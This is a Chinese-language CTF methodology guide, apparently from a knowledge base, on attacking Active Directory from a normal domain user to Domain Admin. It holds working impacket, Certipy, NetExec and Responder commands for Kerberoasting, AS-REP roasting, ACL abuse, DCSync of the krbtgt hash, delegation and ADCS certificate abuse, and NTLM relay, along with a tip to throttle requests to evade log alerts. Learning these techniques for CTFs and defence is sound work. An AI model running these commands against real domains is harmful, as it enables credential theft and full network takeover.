---
title: CTF Misc - Active Directory 攻击路径
categories:
  - misc
topics:
  - Kerberoasting
  - AS-REP
  - BloodHound
  - DCSync
  - 委派
  - ADCS
signals:
  - 域环境
  - Kerberos
  - BloodHound
  - 域控
  - SPN
load_when: 题目给域环境/域凭证，需要从普通域用户打到 Domain Admin 或拿域内 flag。
---

# CTF Misc - Active Directory 攻击路径

> **适用版本**: Windows Server 2016–2025 域、Kerberos、ADCS
> **最后更新**: 2026-11-29
> **覆盖**: 域枚举、Kerberoasting/AS-REP、ACL 滥用、DCSync、委派、ADCS、NTLM 中继、BloodHound 路径
> **参考**: HackTricks AD、BloodHound 文档、impacket

## Table of Contents

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 题目给 `user:password`、域 `CORP.LOCAL`。
- 端口 88/389/445/5985 开放。
- 有 `GetUserSPNs`/`bloodhound` 提示。
- 需要找 `da.txt`/域控上的 flag。

### 5 分钟检查清单

```bash
nxc smb dc.corp.local -u user -p pass
nxc ldap dc.corp.local -u user -p pass --users
bloodhound-python -u user -p pass -d corp.local -ns dc.corp.local -c All
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| 有 SPN 用户 | Kerberoasting |
| 关闭预认证 | AS-REP roasting |
| ACL 可写 | 权限提升链 |
| 有 ADCS | ESC1/ESC8 |
| SMB 未签名 | NTLM 中继 |
| 委派配置 | 横向到服务 |

## 核心知识点

### 1. 域枚举

```bash
# 无凭证
enum4linux-ng -A dc.corp.local
nxc smb 10.0.0.0/24

# 有凭证
nxc smb dc -u user -p pass --shares --users --groups
nxc ldap dc -u user -p pass --trusted-for-delegation --admin-count
```

BloodHound（`bloodhound-python` + neo4j）找最短路径到 Domain Admins。

### 2. Kerberoasting

对有 SPN 的服务账户请求 TGS，离线破解：

```bash
impacket-GetUserSPNs corp.local/user:pass -dc-ip dc -request
hashcat -m 13100 hashes.txt rockyou.txt
```

无需高权限，只要普通域用户。

### 3. AS-REP Roasting

对关闭“需要预认证”的账户：

```bash
impacket-GetNPUsers corp.local/ -usersfile users.txt -dc-ip dc -format hashcat
hashcat -m 18200 asrep.txt rockyou.txt
```

### 4. ACL 滥用

BloodHound 边：

| 权限 | 利用 |
| --- | --- |
| `GenericAll` on user | 改密码/设 SPN |
| `GenericAll` on group | 加成员 |
| `WriteDACL` | 给自己加 DCSync |
| `ForceChangePassword` | 改密 |
| `AddMember` | 加入高权组 |
| `WriteOwner` | 接管对象 |

```bash
impacket-owneredit -action write -new-owner user -target victim corp/user:pass
impacket-dacledit -action write -rights DCSync -principal user -target dc
```

### 5. DCSync

拥有 `Replicating Directory Changes` 权限时：

```bash
impacket-secretsdump corp.local/user:pass@dc -just-dc
```

拿 `krbtgt` 哈希 → Golden Ticket。

### 6. 委派

- **非约束委派**：`TRUSTED_FOR_DELEGATION`，配合打印机/Spooler 强制认证。
- **约束委派**：`msDS-AllowedToDelegateTo`，S4U2Self/S4U2Proxy。
- **RBCD**：`msDS-AllowedToActOnBehalfOfOtherIdentity`，需写权限 + 机器账户。

```bash
impacket-getST -spn cifs/dc -impersonate administrator corp/user:pass
```

### 7. ADCS

```bash
certipy-ad find -u user@corp.local -p pass -dc-ip dc -vulnerable
```

- **ESC1**：模板允许请求者指定 SAN + 客户端认证。
- **ESC8**：HTTP 注册端点 + NTLM 中继 → 证书 → PKINIT 拿 TGT。

```bash
certipy-ad req -u user@corp.local -p pass -ca CA -template Vuln -upn administrator@corp.local
certipy-ad auth -pfx administrator.pfx -dc-ip dc
```

### 8. NTLM 中继

SMB 签名未强制时：

```bash
responder -I eth0 -rdw
impacket-ntlmrelayx -tf targets.txt -smb2support
```

或中继到 LDAP/ADCS HTTP 端点。

### 时效性：当前版本窗口与失效分层

- **分层口径**：L1 规范/协议层（Kerberos 票据语义、NTLM 挑战响应、SMB/LDAP 签名要求）｜L2 实现/库层（impacket、Certipy、NetExec、BloodHound 的具体版本行为）｜L3 工具/环境层（Windows Server 2025 默认策略、时钟同步、端口暴露）｜L4 题型/出题层（靶场式 AD 题与 CTF 单域题的差别）；L1 的路径十年有效，L3 的一次默认策略变更就能让整条链断掉。
- **L1｜Kerberoasting**：仍然成立。对有 SPN 的账户请求 TGS 再离线爆破，只需普通域用户，原理不随版本变；变化在加密类型，域强制 AES 后拿到的是 etype 17/18，hashcat 要换 `19600/19700` 系列，判据是先看票据 etype 再选模式。
- **L1｜AS-REP Roasting**：仍然成立。对关闭"需要预认证"的账户直接要 AS-REP，判据是用户属性 `DONT_REQ_PREAUTH`；`-m 18200` 只对 RC4 票据有效，AES 票据要换对应模式（以 hashcat 示例哈希为准），否则跑再久也解不出。
- **L1｜NTLM 中继**：已失效。Windows 11 24H2 与 Windows Server 2025 起 SMB 出站与入站默认强制签名，Responder 抓到的 NTLM 响应无法再直接中继到 SMB 文件共享；剩下的路径是未开 EPA 的 LDAP 与 ADCS HTTP 端点。
- **L1｜NTLMv1**：已失效。微软已从 Windows 11 24H2 与 Windows Server 2025 移除 NTLMv1，2024 年把全部 NTLM 标为 deprecated，2026 年初又公布了默认禁用 NTLM 的计划（以官方公告为准）；靠 NTLMv1 降级的老 writeup 只能打在旧系统上。
- **L2｜impacket 套件**：仍然成立。`GetUserSPNs`、`GetNPUsers`、`secretsdump`、`getST` 在 0.12/0.13 线仍是主力，命令名与参数基本未变；风险在依赖，Python 3.13 环境里要确认 pyOpenSSL 与 cryptography 已跟上，否则报的是导入错误而不是认证错误。
- **L2｜Certipy 与 ADCS**：条件可用。ESC1（模板允许请求者指定 SAN 加客户端认证）仍是最常见入口，`certipy-ad find -vulnerable` 的判定逻辑没变；ESC8 依赖未开 EPA 的 HTTP 注册端点，2023 年后微软在 ADCS 上推进 EPA 强制，默认环境的窗口明显收窄。
- **L2｜BloodHound CE**：条件可用。2023 年起社区版 BloodHound CE 取代旧版，`bloodhound-python` 采集的 zip 仍能导入，但 CE 后端换成 Neo4j 5 后，老教程里的 Cypher 查询要改写；最短路径查询本身不受影响。
- **L3｜NetExec（nxc）**：仍然成立。`nxc smb`/`nxc ldap` 已取代 CrackMapExec 成为默认，2023 年分叉后命令前缀从 `cme` 变 `nxc`，老 writeup 里的 `crackmapexec` 在 Kali 2023 之后的镜像里要么没有要么行为不同。
- **L3｜Kerberos 的 5 分钟时钟容忍**：仍然成立。默认偏差超过 5 分钟就报 `KRB_AP_ERR_SKEW`，容器与 CI 环境的时钟漂移仍是最常见失败原因；先 `ntpdate` 或 `rdate` 对齐再打，比换工具更快。
- **L4｜题型重心**：条件可用。CTF 里的 AD 题多为单域加直接给凭证，2023 年后更多走"ADCS 提权加委派"组合而不是单点 Kerberoast；纯 Kerberoast 已降为热身，判据是题目有没有给 CA 名或模板名。
- **验证**：`nxc smb <dc> -u user -p pass` 输出里的 signing 字段能直接确认目标是否强制签名，`impacket-GetUserSPNs corp/user:pass -dc-ip <dc> -request` 输出的 etype 决定 hashcat 模式，两步就能判定本文的 Kerberoast 与中继路径是否还成立。

## 攻击链与解题流程

### Step 1：拿初始凭证

题目常给一个低权用户；或通过 Web/服务漏洞拿 shell。

### Step 2：枚举路径

BloodHound + `nxc` 找可写 ACL、SPN、委派、ADCS。

### Step 3：提权

- Kerberoast → 破解 → 服务账户。
- ACL → 改密/加组/DCSync。
- ADCS → 证书 → 域管。
- 委派 → 冒充。

### Step 4：拿 flag

域控 `C:\Users\Administrator\Desktop\flag.txt`、`\\dc\C$\flag`、NTDS.dit。

## 常见变体与绕过

- **Kerberos 仅**：无 445 时用 88 端口攻击。
- **禁用 NTLM**：走 Kerberos/PKINIT。
- **受保护用户**：不能委派，改打 ACL。
- **Tier 0 隔离**：从工作站跳到 Tier 0 需额外链。
- **日志告警**：控制请求频率。

## 工具与脚本模板

### Kerberoasting

```bash
impacket-GetUserSPNs corp.local/user:pass -dc-ip 10.0.0.10 -request -outputfile spn.txt
hashcat -m 13100 spn.txt /usr/share/wordlists/rockyou.txt
```

### AS-REP

```bash
impacket-GetNPUsers corp.local/ -dc-ip 10.0.0.10 -usersfile users.txt -format hashcat -outputfile asrep.txt
hashcat -m 18200 asrep.txt rockyou.txt
```

### DCSync

```bash
impacket-secretsdump corp.local/user:pass@10.0.0.10 -just-dc-user krbtgt
```

### BloodHound

```bash
bloodhound-python -u user -p pass -d corp.local -ns 10.0.0.10 -c All
# 导入 neo4j，查 shortest path to Domain Admins
```

## 易错点与验证

| 易错点 | 现象 | 修正 |
| --- | --- | --- |
| 时钟偏差 | Kerberos 失败 | 同步时间 |
| DNS 不对 | 找不到 DC | 指定 `-dc-ip`/`-ns` |
| 哈希格式 | hashcat 不识别 | 用 `-m 13100/18200` |
| 权限不足 | secretsdump 拒绝 | 先拿 DCSync 权限 |
| 委派不可用 | 服务无 SPN | 换路径 |
| 证书模板错 | 请求失败 | `certipy find` 确认 |

## 进阶方向

- 域信任与跨域攻击。
- ADCS 其他 ESC（ESC2–ESC15）。
- Kerberos 中继（Bronze Bit）。
- 云 AD（Entra ID）混合。

## 参考来源

- [HackTricks - Active Directory](https://hacktricks.wiki/en/windows-hardening/active-directory-methodology/index.html) — 访问于 2026-11-29
- [BloodHound 攻击路径](https://docs.bytejmp.com/active-directory/bloodhound/attack-paths) — 访问于 2026-11-29
- [impacket](https://github.com/fortra/impacket) — 访问于 2026-11-29
- [NetExec](https://github.com/Pennyw0rth/NetExec) — 访问于 2026-11-29
- [Certipy](https://github.com/ly4k/Certipy) — 访问于 2026-11-29
- [PayloadsAllTheThings - AD Attack](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Active%20Directory%20Attack.md) — 访问于 2026-11-29
